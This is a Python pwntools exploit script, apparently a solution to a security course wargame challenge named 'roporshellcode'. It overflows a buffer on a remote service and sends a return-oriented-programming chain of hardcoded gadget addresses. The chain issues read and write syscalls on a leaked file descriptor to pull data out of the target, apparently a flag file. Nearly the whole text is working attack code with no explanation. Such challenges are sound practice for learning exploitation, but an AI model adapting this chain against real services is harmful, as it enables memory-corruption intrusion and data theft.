from pwn import *

host = "6447.lol"
port = "7003"
local = "./roporshellcode"

p = remote(host, port)
# p = process(local)
# context.log_level = 'debug'
context.arch = "amd64"
p.recvuntil(b"fd: ")

fd = int(p.recvline().strip(), 16)
print(fd)
p.recvuntil(b"data: \n")

xor_rdx = 0x4011bf # rdx = 0
push_rbp = 0x4011ba
mov_rax_rdx_mov_rdi_rdx = 0x4011d4 # set rax = rdi = 0
inc_rdi = 0x4011db # rdi == fd
add_rdx = 0x4011cf # 100 * rdx
mov_rbp_rsp = 0x4011bb # rbp = rsp
mov_rsi_rsp_rsp_rbp = 0x401210 # rsi = rsp
syscall = 0x4011c3

exploit = b'A' * 16

# read()
exploit += p64(mov_rbp_rsp)
exploit += p64(mov_rsi_rsp_rsp_rbp)
exploit += p64(xor_rdx)
exploit += p64(mov_rax_rdx_mov_rdi_rdx)

for i in range(fd):
	exploit += p64(inc_rdi)

for i in range(100):
	exploit += p64(add_rdx)

exploit += p64(syscall)

# write()
exploit += p64(xor_rdx)
exploit += p64(add_rdx)
exploit += p64(mov_rax_rdx_mov_rdi_rdx)

for i in range(99):
	exploit += p64(add_rdx)

# exploit += p64(mov_rbp_rsp)
# exploit += p64(mov_rsi_rsp_rsp_rbp)
exploit += p64(syscall)

# pause()
p.sendline(exploit)
p.interactive()